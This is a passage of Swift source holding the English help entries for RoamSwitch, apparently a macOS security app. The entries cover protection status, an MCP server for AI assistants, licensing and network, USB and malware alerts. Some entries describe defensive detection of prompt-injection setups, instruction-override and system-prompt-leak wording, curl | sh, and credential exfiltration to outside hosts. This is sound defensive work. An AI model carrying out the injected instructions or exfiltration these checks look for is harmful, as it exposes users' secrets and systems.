                • Protection status: a window that lists, guard by guard (36), whether each protection that is switched on really works. Open it from the menu (Mac Security Diagnosis > 🛡️ Protection status…) or with "Show all protections…" on the card at the top of the diagnosis report (a summary and only the protections that are not working). There are five states: Working, Partly working, Not working, Off and Pro only. A protection that is not working shows its reason code (such as `pro_not_active`, `helper_not_connected`, `system_extension_not_approved`) and a sentence on the cause and the fix; depending on the reason, there is also a button: "Activate Pro…", "Approve the helper…" or "Open System Settings…". It reloads every 15 seconds and with "Check again". A Pro feature that is on only by default on a Mac without Pro shows "Pro only" and is not counted as a fault. While a protection is not working or works only in part, the top of the menu also has a line: "⚠️ Some protections are not working (N). See why…" when some do not work, "⚠️ Some protections work only in part (N). See why…" when only some work in part, and "⚠️ Not working: N. Working only in part: M. See why…" when both kinds exist. The verdict comes from the same data as the menu marks, the notifications and the MCP tool `get_guard_status`. When the update of the detection data has stopped (`state_stale`), it is not a notification; it shows only in the menu and in this window. Every row says what the protection watches (its purpose) and where it is in the menu. A row that does not work also shows the cause, what it means for detection, the status (which input stopped, the number and time of restarts, the names of files that could not be read and why), numbered steps and the buttons that can be pressed (open the Full Disk Access settings, restart this guard, open this feature and so on). The menu tooltip and the notification start with the same sentences (name, purpose, input, cause, effect). The readers of `get_guard_status` carry examples of what the last scan could not read (skippedSamples: path and reason, at most 5).
                • Weakened-setting notice (on by default): after a diagnosis, a setting that passed (or did not apply) last time and fails now is reported in one notification. It covers 10 settings that stay as they are (SSH, sudo, SIP, Gatekeeper, automatic updates, XProtect, the browser's phishing protection, the accessory connection protection, FileVault, backup recency). What changes with the moment (Wi-Fi, ARP, exposed ports) is left out, and so are the firewall items, whose result depends on the network you are connected to. A check that could not be measured is not counted. The first diagnosis only records, the same item is not repeated within 24 hours, and a weakening that happened while the notice was off is not reported when it is turned on. Nothing is sent. Turn it off with “Notify when a setting is weakened” in the menu; its state is configRegressionNotice in `get_guard_status`. The Linux edition has the same feature (the daemon does it after its hourly audit, with no Pro distinction).
                • Notices that protection stopped or became weaker (a guard stopped, the helper or the Endpoint Security extension stopped, the protection state could not be read, a sharing-service switch failed, a Tailscale exit node is offline or its route is not protected): sent to Free as well as Pro (banner and notification history). The same text is not repeated within 10 minutes, and a maintenance window keeps them quiet, as for Pro. Detection notices are not changed.
                • Browser extension permission audit (menu item “🧩 Audit browser extension permissions…”): reads the manifest.json of the extensions of Chromium-family browsers and grades them by the combination of permissions. debugger is high; every-site access together with webRequest, cookies, tabs or scripting is medium; nativeMessaging, proxy, management and a strong permission that is only requested later are info. An extension loaded in developer mode, or one that updates from somewhere other than a store, gets a note instead of a grade. From the state you marked as reviewed, a new extension or a wider permission is announced automatically (the notification is Pro; a notice only, nothing is stopped). Nothing is sent over the network and the list stays on this Mac. Firefox is not read.
                """,
                recommendation: "Open the audit report regularly, work through the ⚠️ items using the fix steps, and keep grade A or better."
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "Background Autonomous Patrol, ClamAV Definition Updates & Scheduled Scans",
                summary: "Every 4 hours, refreshes the security audit, ports, USB devices, and XProtect status in the background (all editions). Pro additionally warns about score drops, updates ClamAV definitions automatically, and runs a daily virus scan.",
                details: """
                • Periodic audit (all editions): about 30 seconds after launch and then every 4 hours, so results stay current even if you stay on one network for hours.
                • Score-drop warning (Pro): notifies when the score falls below 80 or 4 or more items fail.
                • ClamAV definitions (Pro): runs `freshclam` silently.
                • Scheduled scan (Pro): once a day, scans `~/Downloads`, `~/Desktop`, and `~/Library/LaunchAgents` with ClamAV. Threats are quarantined automatically with an urgent alert; a clean result is a quiet completion notice. If only the EICAR test signature is found, nothing is shown and it's recorded to notification history.
                """,
                recommendation: "On Pro, install ClamAV so definition updates and scheduled scans run automatically."
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "Simulation (Self-Test) Tools",
                summary: "Safely test that ransomware defense, the malware-detection air-gap, and Docker risk detection work, without any real attack or file damage.",
                details: """
                • Where: at the bottom of Malware Protection (XProtect & ClamAV).
                • 🚨 Ransomware Defense Simulation (Test Mode)…: runs the same steps as a detected encryption attempt to check the air-gap and emergency window. No files are harmed.
                • 🚨 Simulate Malware-Detection Air-Gap (Test)…: runs the same steps as a real XProtect detection to check containment and the emergency window. The event is labeled as a simulation.
                • ⚠️ Docker Risk Detection Simulation (Test Mode)…: checks that the privileged-container notification arrives. Docker isn't touched.
                • Note: the air-gap tests really do cut the network temporarily. Release from the emergency window (the simulations count as high confidence, so they do not release themselves after 10 minutes; after up to 1 hour they drop to degraded mode).
                • To test download protection you can use a harmless EICAR test file (no banner; it's recorded in notification history).
                """,
                recommendation: "Run a simulation once after activating Pro or changing settings to confirm notifications and the air-gap behave as expected."
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "Privileged Helper Tool (RoamSwitchHelper, XPC)",
                summary: "Only operations that need root (PF firewall, sharing services, DNS, air-gap, and so on) are performed by a privilege-separated LaunchDaemon helper over XPC.",
                details: """
                • Privilege separation: the main app runs with normal user rights and delegates only pf rule changes, sharing daemon control, DNS settings, ARP pinning, critical-file hashing, and similar tasks to `RoamSwitchHelper`.
                • Registration: registered via macOS's SMAppService as a LaunchDaemon bundled inside the app. First use requires approval in System Settings → General → Login Items & Extensions. It can't be registered if the app isn't in the Applications folder (faq_install_location).
                • Companion daemons: helper LaunchDaemons for the air-gap failsafe (auto-release after 10 minutes for low-confidence triggers, degraded mode after the cap for high-confidence ones) and the boot gate (up to 90 seconds) are also registered.
                • Verification: code signatures (Team ID) are checked on XPC connections, rejecting calls from unauthorized processes.
                • Re-approval after an update: the app automatically tries to swap in the new helper, but macOS can still leave it pending re-approval. When that happens, the menu bar icon switches to a warning showing “⚠️ Re-approval needed after update”, and a notification tells you as well.
                • Saving state files: the state files the helper and the app save are written to a temporary file in the same folder, flushed to disk, then renamed into place. A destination that is a symbolic link is not written. A file that several processes update, such as the app and the MCP server, is locked before it is read and written. JSON in which one key appears twice is treated as damaged, never as an empty record.
                """,
                recommendation: "Approve the helper when prompted on first launch. If it isn't approved, the menu shows “⚠️ Approve the helper…”. If this warning or notification appears after an update, the same steps (System Settings > General > Login Items & Extensions) re-approve it."
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "MCP Server Integration (Access for AI Assistants)",
                summary: "RoamSwitch.app includes an MCP (Model Context Protocol) server, so AI assistants such as Claude can ask about your Mac's security state. No tool changes settings, protection levels, ports or devices. Only three tools write anything, and only to their own record files.",
                details: """
                • Transport: local stdio only. Binary: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`.
                • Main tools (43 in total): `get_security_report` (security audit), `verify_security_findings` (re-checks whether audit findings are still present; read-only; `change` tells a fix from a check that never applied), `get_exposed_ports`, `get_guard_status`, `audit_url_safety`, `audit_secrets`, `audit_mcp_configs` (audits MCP client config files for risky entries, including a server that reads text other people wrote sitting next to one that can run commands or send data off the machine (the setup indirect prompt injection needs); local, read-only; also opens as a window from Malware Protection → “🧩 Audit MCP config (AI integrations)…”), `audit_agent_setup` (audits the instruction files, skills and OpenClaw settings given to AI agents for risky content such as invisible Unicode characters, instruction overrides, curl | sh and the shape of secret exfiltration; it also checks agent memory with the same rules, and in the registered projects the `.vscode/tasks.json` (tasks that run when the folder is opened) and `.github/workflows` (pull-request code run with secrets, untrusted text pasted into scripts, third-party actions not pinned to a commit); for Claude Code settings (`settings.json` and `settings.local.json` in `~/.claude` and in the `.claude` folder of each registered project) it also checks for a permission mode that runs everything without asking, an allow rule that permits any command, hooks and a changed API endpoint, and reports settings that became looser since the state was marked as reviewed (a deny rule removed, a broad allow rule or a hook added, the permission mode raised, the sandbox switched off); rule and command text is never returned; local, read-only; also opens as a window from Malware Protection → “🤖 Audit AI agent instruction files…”), `audit_security_logs`, `get_quarantine_status`, `get_notification_history`, `get_canary_status`, `get_port_anomaly_incidents`, `get_ssh_guard_incidents` (SSH brute-force records and recent SSH logins; read-only), `get_runtime_threat_status`, `get_incident_timeline` (containment incident timeline),`run_container_image_scan`(compares the packages of one local Alpine, Debian or Ubuntu image, read from docker save, with the CVE map of its own distribution and release; other distributions and releases are reported as not covered; nothing is run in the image; read-only),`run_container_version_check`(checks the upstream version of each running container, nginx's NGINX_VERSION, against the project's published advisories; docker output only, other environment variables are discarded; read-only),`get_detection_coverage` (lists attack techniques RoamSwitch can and cannot detect; read-only), `get_network_history` (network history learning), `get_system_timeline` (a daily record of listeners, Homebrew packages and the hashes of the main configuration files, and what changed; read-only), `get_privilege_escalation_paths` (runs the installed PathScope as you and returns how an account could reach root; read-only), `get_access_log_report` (runs the installed AccessScope as you and returns attacks found in the web server, SSH and auth logs you can read; read-only), `get_link_guard_status` (Link Guard mode, where it is enforced, the allow and extra block lists and the last 7 days of blocks; read-only), `get_vpn_status` (the VPN-on-untrusted-networks settings; whether the tunnel is up is not visible here), `verify_fim` (re-hashes the critical system files you can read and compares them with the saved baseline; read-only), `run_package_cve_scan`, `run_package_cve_scan_languages`, `run_active_vuln_scan` (non-destructive probes to 127.0.0.1 only), `run_npm_audit_signatures` (contacts the npm registry; Pro, opt-in), and `get_app_help` (this knowledge base).
                • Process execution log (Pro, read-only): `search_exec_events` (search launch events) and `get_process_tree` (ancestors and descendants of a process).
                • Resources: 4 documents (`roamswitch://docs/features`, `roamswitch://docs/alerts-and-messages`, `roamswitch://docs/settings-guide`, `roamswitch://docs/troubleshooting`), 5 skills (`roamswitch://skills/<name>`: step-by-step procedures for an AI agent to judge port anomaly alerts, active scan and package CVE findings, and ransomware and the incident timeline, and to close out findings) and 31 threat briefs (`roamswitch://threat-briefs/<actor>`: references on nation-state actors, with the RoamSwitch features that match). 40 resources in all.
                • More read-only tools: `get_ransomware_entropy_guard_status` (the entropy-based mass-encryption alerts, the programs and folders you excluded from that guard), `get_browser_credential_watch_status` (reads of browser password and cookie stores by other programs, and the notices you stopped), `get_sensor_audit_results` (results of audits pulled back from a paired RoamSwitch Sensor; it never requests an audit), `get_vulnerability_scan_history` (when each active-scan probe last ran on which port, with the outcome).
                • audit_url_safety network checks: by default `audit_url_safety` analyzes on this Mac only and sends nothing (`networkChecks` is `disabled`). When you turn on “Let AI tools (MCP audit_url_safety) check redirect targets and an email's DNS too” in the link check window (Malware Protection → “🔗 Check a link manually…”; off by default), it does for the link an AI hands over what that window does: HEAD requests along the redirects (at most 5 hops, 3 seconds to connect and 3 to transfer each, no page body, no cookies or Referer, no proxy), the start date of the TLS certificate, and MX, SPF and DMARC lookups for an email address. It never connects to loopback, private, link-local, CGNAT, unique-local or cloud-metadata addresses (a redirect to one ends the trace and `redirectBlockedReason` says why), and it allows 10 checks a minute, URLs up to 2048 characters and 30 seconds a call. Because the AI chooses the address, the URL itself can reach the host it names: turn it on only if you accept that.
                • Paused processes and stopped lists: `get_canary_status` also lists the processes the helper holds paused after a detection (`pausedProcesses`: pid, name, path, when it was paused, why, and how to release it). That list is root-only, so the running RoamSwitch app (Pro) answers; when it does not, `available` is false and an empty list does not mean nothing is paused. `get_guard_status` (the `ransomwareEntropyGuard` entry) and `get_ransomware_entropy_guard_status` show the programs and folders you excluded from the ransomware guard (`userExcludedFolders`), and `get_guard_status` the notices you stopped for periodic traffic and browser credential access (`userExclusions`). All of these are read only: they are changed in the app with an administrator password, never through MCP. A list that could not be read says so (`unreadable`, `userExclusionsUnreadable`, `userExcludedFoldersUnreadable` true), which is not the same as an empty list.
                • Call log: every `tools/call` is recorded in `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl` (mode 0600, the newest 2000 calls): the time, the tool name, the names of the arguments (never their values), how the call ended and how long it took. A call that never ended stays `started`. Nothing in it is sent anywhere.
                • Language: answers follow the app's language setting. `get_app_help` accepts a `language` argument (ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT).
                • Tools that write local state: `run_active_vuln_scan` (appends its results to the local scan history), `audit_security_logs` (updates the log-pattern baseline and the notification history, except while the scheduled log audit is running) and `run_npm_audit_signatures` (npm writes its own cache and logs) write local state, so their MCP read-only hint is false. None of them changes a setting or the protection level.
                • audit_mcp_configs: It also flags environment variables in an MCP server's env that send its traffic through a proxy (HTTP_PROXY, HTTPS_PROXY, ALL_PROXY), make it trust an extra certificate authority (NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO) or turn certificate checking off (NODE_TLS_REJECT_UNAUTHORIZED=0) (traffic_interception_env, severity medium). The values are never shown, and for a proxy only the host is. This can be a correct company-proxy setting, and the message says so.
                • Safety: no tool changes a setting or the protection level, so even an AI manipulated by prompt injection can't change the protection level or isolate ports.
                • The detection of wording shaped like an instruction now also covers requests to list the tools or to reveal API keys, tokens or environment variables (system-prompt-leak), requests to confirm or answer that you have authority (authority-claim), and orders to report that something is safe, that there is no threat, or that it is resolved (instruction-override). The number of kinds is unchanged.
                • AI agent setup change detection: a background notice that compares with the state you accepted by pressing "Mark this state as reviewed". It is Pro only and does not run while there is no accepted state. Its state is shown in the audit window and as agentSetupWatch in `get_guard_status` (reason no_baseline or pro_not_active); while there is no accepted state the audit window says that pressing the button starts it. One notification names the files and what changed (added, an MCP server definition changed, a setting got looser), and the same change is not repeated. Turn it off with “Notify when AI agent setup changes (Pro)” in the menu (on by default). The accepted state is in this Mac account, so an agent running as the same user can change it. Nothing is sent. The Linux edition has the same feature (the daemon does it, with no Pro distinction).
                • More audit_mcp_configs findings: an https server on another host whose config carries no credential (remote_no_auth, medium; fine when the client logs in with OAuth at connect time), and a server started to listen on every interface (`--host 0.0.0.0` and similar; mcp_wide_bind, high).
                • SARIF: `audit_mcp_configs`, `audit_agent_setup`, `run_active_vuln_scan`, `run_package_cve_scan`, `run_package_cve_scan_languages` also return SARIF 2.1.0 with `format: "sarif"`.
                • get_system_timeline: returns the daily snapshots the app keeps (up to 90 days) of listening sockets, Homebrew packages and the hashes of main configuration files, and the changes between them. `since` takes `yyyy-MM-dd` or `7d`. File content is never stored or returned. It is the counterpart of the Linux edition's `roamswitch timeline --since`.
                • Pre-run check for AI coding agents (agent-check): call `RoamSwitchMCPServer agent-check` from a Claude Code PreToolUse hook and it checks the destination before a tool runs. It answers deny for a cloud metadata address (169.254.169.254 and the like), and ask when one call holds both a credential file (.ssh, .aws, .env and so on) and a destination outside this Mac's network. Loopback and private addresses, and calls with nothing to report, print nothing and exit 0, so the agent's own permission prompt works as before. `--print-hook-config` only prints an example to paste and never changes a setting. It is an aid to detection, not a wall: what is inside a script file, variables, command substitution, commands split apart and base64 cannot be seen, names are not resolved, and it never connects to the network. The log (`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`) keeps only the tool name and the reason key, never the values.
                """,
                recommendation: "See faq_mcp_setup for setup. You can ask in plain language, like “Is my Mac secure right now?” or “What does this notification mean?”"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Pro Lifetime License (One-Time Purchase, Up to 2 Macs)",
                summary: "Pro is a one-time lifetime license (¥2,980 / $19.99) usable on up to 2 Macs. The Ed25519-signed license token is verified on the device, so Pro keeps working offline after activation.",
                details: """
                • Pro features: the automatic defenses marked (Pro) in the menu (ransomware bait-file detection, XProtect-linked cutoff, unknown-port auto-block and dev server isolation, ARP spoofing auto-block, gateway ARP/NDP pinning, VPN tunnel, BadUSB and USB storage guards, Web & Mail Protection, DNS Threat Protection, Link Guard, Bluetooth auto-off, ClickFix defense, auto-launch registration monitoring, Docker risk detection, critical file tampering monitor, scheduled log audit), real-time threat notifications, patrol warnings and scheduled scans, CSV export of logs, and more.
                • License types: Pro Lifetime (2 Macs) and Team Lifetime (5 Macs).
                • Activation: enter your license key (ROAM-XXXX-…) from "💎 Activate / Buy Pro…". The signed token issued by the server is verified with the public key inside the app and stored in the Keychain.
                • Deactivation: from the license window. It removes the license from this Mac and frees the seat on the server (local deactivation always happens even if the network request fails).
                • On lapse: Pro-only guards are turned off automatically, and the VPN tunnel and port isolation are released.
                """,
                recommendation: "Consider Pro if you want automatic containment, real-time defense, and patrol warnings. When replacing a Mac, deactivate on the old one first, then activate on the new one."
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "Settings presets (Light, Balanced, Standard security, Maximum security)",
                summary: "\"Settings preset\" at the top of the menu switches the automatic defenses and a few intervals together. It is a Pro feature. Right after Pro is activated the setting is Balanced, and Standard security is offered once.",
                details: """
                • The four settings: Light keeps the resident resource use to a minimum and leaves the core detections on. Balanced balances resource use against security and is almost the shipped default (the only difference is that the start-up file walk of the home folder runs every 300 seconds instead of 60). Standard security is the ordinary setting that does not weigh resources: it adds the process-execution record, the file-open record, ClickFix auto-isolation and short check intervals. Maximum security turns on every protection that can be set, including those that add false positives, stop your work or send data out.
                • Free: the menu shows "Settings preset (Pro)…", which opens the licence window. Nothing is changed.
                • A Mac newly set up: right after Pro is activated the setting is Balanced. A Mac that already has Pro keeps its values on update (the menu shows "Default settings").
                • Right after Pro is activated, Standard security is offered once ("Apply Standard security" or "Keep Balanced"). The list of changes is the one shown when you choose the preset. Maximum security is not offered: it is applied only when you choose it in the menu. It is not offered again after the licence was removed and added back, or after it lapsed and was renewed.
                • Before anything is written, one confirmation lists what changes. The confirmations of the single guards do not appear. The confirmation of Maximum security lists, one line each, every item that adds false positives, stops work, sends data out or isolates the network.
                • Undo: "Undo applying ..." in the submenu puts back the values from before the last application (one level; not the one before).
                • Changing even one setting by hand shows "Custom" in the menu.
                • What a preset does not change: the network trust settings (registered networks, the protection level away from home, manual overrides), allow-lists, watched folders, SSH thresholds, the VPN, Sensor pairing and event forwarding. Permissions such as Full Disk Access cannot be granted by a preset; what is missing is listed after it is applied.
                • Nothing is applied during an Air-Gap isolation. Release it with "Release Air-Gap isolation" in the menu first.
                • MCP: `preset` in `get_guard_status` reads the current preset (`selected`, `matches`, `lockedByLicense`, `differsFromSelected`). MCP cannot change it.
                """,
                recommendation: "Choose Light to save resources, Balanced for everyday use and Standard security for denser detection. For Maximum security, read the confirmation line by line before choosing it."
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsEnNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ ARP Spoofing (MITM) Alert",
                summary: "Shown when there are signs of a device on your network impersonating the router (gateway) to eavesdrop on or tamper with your traffic.",
                details: """
                • Cause: an attacker sends forged ARP replies so your traffic flows through them (man-in-the-middle). Detected when the gateway's IP stays the same but its MAC address suddenly changes. A router reboot or mesh Wi-Fi handoff can also cause it.
                • Automatic defense: on Maximum Lockdown with "Auto-block on ARP spoofing (network impersonation) detection (Pro)" enabled, immediate air-gap containment. On other levels, notification only, and the menu shows "ARP spoofing detected — cut all network now".
                """,
                recommendation: """
                1. Stop entering passwords, making payments, or doing work traffic on this network immediately.
                2. On public Wi-Fi or any unfamiliar network, choose "Cut all network now" from the menu or turn Wi-Fi off.
                3. If you need internet access, switch to a safe connection such as tethering or the VPN tunnel.
                4. Keep using the network only if you know it's a false positive, for example right after restarting your home router.
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ Possible Evil-Twin Wi-Fi network detected",
                summary: "Shown when the name (SSID) of the Wi-Fi you joined is very similar to a network you've used before. It may be a malicious fake access point (Evil Twin).",
                details: """
                • Cause: an attacker sets up a fake access point whose name differs from a legitimate one by just one or two characters to lure people in. Network history learning (feat_network_history_guard) judges this from the edit distance to learned names and the different gateway hardware.
                • False-positive control: short names and extra SSIDs broadcast by the same gateway hardware don't trigger it.
                • Automatic defense: notification only. As an unregistered network, the Default Away Protection level applies.
                """,
                recommendation: """
                1. Don't log in or enter personal information on this Wi-Fi.
                2. Confirm the official network name (signs in the shop or office) and disconnect if it doesn't match.
                3. If you must keep using it, connect the VPN tunnel.
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ Connected to Unencrypted Wi-Fi",
                summary: "Shown when you join an open Wi-Fi network without a password or encryption (WPA2 / WPA3), or an old WEP network.",
                details: """
                • Cause: the wireless link isn't encrypted, so anyone nearby can capture the traffic.
                • Automatic defense: if the network is unregistered, Default Away Protection (initially Maximum Lockdown) blocks inbound connections and sharing services.
                """,
                recommendation: """
                1. If possible, connect the VPN tunnel or switch to a trusted connection such as tethering.
                2. Avoid logging in or entering personal information on sites that aren't HTTPS.
                3. Confirm in the menu that the protection level is Maximum Lockdown.
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 Automatically blocked an unknown listening port",
                summary: "Shown when a program that wasn't exposed before started exposing a port to the LAN on 0.0.0.0 and access from outside was blocked automatically (“Detected an unknown listening port (blocking failed)” is shown if blocking didn't succeed).",
                details: """
                • Cause: a dev server starting (Next.js, Vite, Python, Docker), a LAN receiver app such as LocalSend or Syncthing launching for the first time, or a backdoor or rogue app starting to listen.
                • Automatic defense: pf blocks external access only (the Mac itself and localhost can still use it). macOS system daemons are excluded.
                """,
                recommendation: """
                1. Check whether you recognize the process name, PID, and port shown in the notification (also visible under "Publicly Exposed Ports").
                2. If it's your own server or a LAN receiver app, allow it with the notification's "Allow" button or from the port audit screen. It stays allowed from then on.
                3. For dev servers, restarting bound to `127.0.0.1` is the safest option.
                4. If you don't recognize it, keep it blocked, quit the process, and run the security audit and a virus scan.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 Unauthenticated database service exposed externally",
                summary: "Shown when a service that often has no authentication by default (Redis, MongoDB, Memcached, Elasticsearch) is exposed to the LAN without firewall protection.",
                details: """
                • Cause: a database or backend service started on 0.0.0.0 while the current protection level allows inbound connections. Anyone on the same network may be able to read or write the data.
                • Automatic defense: notification (Pro), not repeated for the same port.
                """,
                recommendation: """
                1. Change the service's listen address to `127.0.0.1` or enable authentication.
                2. If you can't fix it right away, open the port under "Publicly Exposed Ports" and choose "🛡️ Port Security Audit…" → "Isolate Port".
                3. Use Maximum Lockdown on public networks.
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ Unauthorized Keyboard / BadUSB Connection Detected",
                summary: "The notification and approval window shown when a new USB keyboard that isn't on the allowlist (or a device pretending to be one, such as a modified cable) is connected and its keystrokes are blocked until approved.",
                details: """
                • Cause: connecting a new external keyboard or docking station, or a keystroke-injection device such as a Rubber Ducky.
                • Automatic defense: only that device's keystrokes are blocked (other keyboards keep working). The "⚠️ Unknown USB Device / Keyboard Detected" window asks for approval.
                """,
                recommendation: """
                1. If it's a trusted keyboard you connected yourself, click "Trust & Allow". It's added to the allowlist and input is enabled.
                2. If you don't recognize it, or it appeared without you connecting anything, click "Reject & Keep Blocked" and unplug the device.
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 This keyboard shows signs of automated (scripted) typing",
                summary: "Shown when a keyboard awaiting approval sends keystrokes at intervals too fast and too uniform for a human. Automated command injection (a BadUSB attack) is highly likely.",
                details: """
                • Cause: a Rubber Ducky, Flipper Zero, Arduino / Digispark, or similar tried to type pre-loaded commands at high speed. Judged by keystroke timing analysis: after at least 5 intervals, a mean of 12 ms or less, or 45 ms or less while very uniform.
                • Automatic defense: the device's keystrokes were already blocked before approval and never reached the Mac. This warning adds evidence for your decision.
                """,
                recommendation: """
                1. Always choose "Reject & Keep Blocked" in the approval window.
                2. Unplug the device immediately and check where it came from (a found USB stick, a gifted cable, and so on).
                3. As a precaution, run the security audit and review auto-launch registrations.
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 Mounted USB Storage as Read-Only / 🔌 Ejected USB storage that is not allowed",
                summary: "Shown when a USB drive or external disk that isn't on the allowlist is connected and has been mounted read-only pending your approval because the system extension isn't running, or has been ejected.",
                details: """
                • Cause: an unregistered storage device was connected. This prevents data theft and malicious files being brought in.
                • Automatic defense: an "Allow USB storage “…”?" dialog appears, and the device is not mounted until you answer (if the system extension isn't running, it is remounted read-only). Choosing Eject ejects it and sends "Ejected USB storage that is not allowed".
                """,
                recommendation: """
                1. If it's your device, choose "Allow read-write" or "Allow as Read-Only". It's added to the allowlist and applied automatically next time.
                2. If you don't recognize it, choose "Eject".
                3. You can change the allowlist later in "USB / BadUSB Guard Settings…".
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 Malware Detected on USB Storage",
                summary: "Shown when the ClamAV scan run before a USB storage device is connected read-write finds infected files.",
                details: """
                • Cause: infected files on the USB drive.
                • Automatic defense: the volume is ejected immediately so the Mac isn't infected.
                """,
                recommendation: """
                1. Format or disinfect the drive in a separate safe environment before using it again.
                2. Run a ClamAV quick scan or folder scan to make sure the Mac itself isn't infected.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 Link Guard: connection blocked",
                summary: "Shown when Link Guard automatically blocked a connection to a suspected scam or phishing site (listed in the threat feed, or a brand homograph).",
                details: """
                • Cause: a link in email or social media, an ad, or an app tried to connect to a known scam domain.
                • Automatic defense: the system extension drops the connection, or the hosts fallback resolves the domain to 0.0.0.0, for any browser or app.
                """,
                recommendation: """
                1. If you didn't expect it, nothing more is needed; don't enter information on that page.
                2. If a legitimate site you need was blocked by mistake, use "Allow once (5 min)" on the notification.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ Link Guard: connection on hold",
                summary: "In warn mode, the notification and front-most panel shown when a connection to a suspected brand-impersonation or scam site has been paused while you decide whether to allow it.",
                details: """
                • Cause: a connection to a domain that triggers a warning (subdomain impersonation, high-risk TLD, and so on).
                • Automatic defense: the connection is paused awaiting your answer. With no answer within about 8 seconds it is blocked (fail-closed). That result isn't cached, so the next visit asks again. Answers you give are remembered.
                """,
                recommendation: """
                1. If you opened it on purpose and trust the site, choose "Allow".
                2. If you don't recognize it or aren't sure, choose "Block" or just wait (it will be blocked automatically).
                3. If it was blocked by mistake, reload the page to be asked again.
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 Dangerous Link / Suspected Phishing (Link Safety Audit)",
                summary: "Shown when the Link Safety Audit (or `audit_url_safety`) judges a URL dangerous because of homographs, a spoofed subdomain, a high-risk TLD, and similar.",
                details: """
                • Checks: homograph characters (Punycode), subdomains imitating major companies, TLDs common in phishing, cleartext HTTP, raw IP addresses, and more.
                • Score: below 50 is Dangerous; 50-79 is Caution.
                """,
                recommendation: """
                1. Don't open the link.
                2. Delete the message and report it to your security team if appropriate.
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ Helper Not Connected",
                summary: "Shown when XPC communication with the privileged helper tool (RoamSwitchHelper) can't be established.",
                details: """
                • Cause: background execution isn't approved in Login Items & Extensions, the helper stopped after a macOS update, or the app is outside the Applications folder (in Downloads or inside the disk image).
                • Impact: operations that need root (switching protection levels, air-gap containment, DNS settings, critical file monitoring, and so on) can't run.
                """,
                recommendation: """
                1. Choose "⚠️ Approve the helper…" in the menu to open the approval steps.
                2. In System Settings → General → Login Items & Extensions, turn on RoamSwitchHelper under Allow in the Background.
                3. Make sure RoamSwitch is in the Applications folder.
                4. If that doesn't help, follow faq_helper_troubleshooting.
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Mac Security Degradation Warning",
                summary: "Sent by the autonomous patrol when the security score falls below 80 or 4 or more items fail (Pro).",
                details: """
                • Cause: a change in settings or environment, such as FileVault or the firewall being turned off, a dangerous port being exposed, or a guard being stopped.
                • Criteria: score below 80, or 4 or more failing items.
                • How often: while the state stays the same, it is not raised at every launch or every 4-hour check. It is raised when an item starts failing, when the score is lower than at the last warning, or once a day. A recovered state starts over.
                """,
                recommendation: """
                1. Choose "Open Security Audit Report…" from the menu (or use the MCP tool `get_security_report`).
                2. Work through the items marked ⚠️ using the fix steps shown.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ Unfixed Vulnerabilities Likely to Be Exploited",
                summary: "Sent when the audit item “Likely-Exploited Vulnerabilities (Installed Software)” newly fails, and again after a day while it keeps failing (Pro; Free users find it in the notification history).",
                details: """
                • Cause: a Homebrew package or PHP still has a vulnerability that CISA has confirmed as exploited (KEV), or whose EPSS is 90% or higher, in an affected version.
                • Interval: checked hourly. Sent when a new vulnerability appears, and once a day while the same ones remain.
                """,
                recommendation: """
                1. Check the names in the notice under “Likely-Exploited Vulnerabilities (Installed Software)” in the audit report ("Open Security Audit Report…" in the menu, or the MCP tool `get_security_report`).
                2. Update Homebrew packages by running `brew upgrade` in Terminal. Reinstall PHP that did not come from Homebrew.
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsEnMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 Quarantined Dangerous Downloaded File",
                summary: "Shown when a file saved from a browser, Mail, or a chat app contained a threat and was moved to the quarantine vault (“quarantine failed” is shown if the move didn't succeed).",
                details: """
                • Cause: the downloaded file contained malware, a trojan, a reverse shell, or similar.
                • Automatic defense: moved to `~/Library/Application Support/RoamSwitch/Quarantine/` so it can't run. If the static signature check flagged it but ClamAV didn't, the notification mentions a possible false positive.
                """,
                recommendation: """
                1. If quarantine succeeded, the file can't run.
                2. Open "📦 Manage Quarantined Files…" and choose "Delete Permanently" if you don't recognize it.
                3. Use "Restore" or "Exclude & Restore" only for certain false positives.
                4. If quarantine failed, delete the file at the path shown in the notification manually.
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 EICAR test signature detected (harmless) — Recorded to Notification History Only",
                summary: "How the harmless EICAR test file used to check antivirus software is handled. It isn't a real threat, so no banner is shown and nothing is quarantined or blocked; it's only recorded in the notification history.",
                details: """
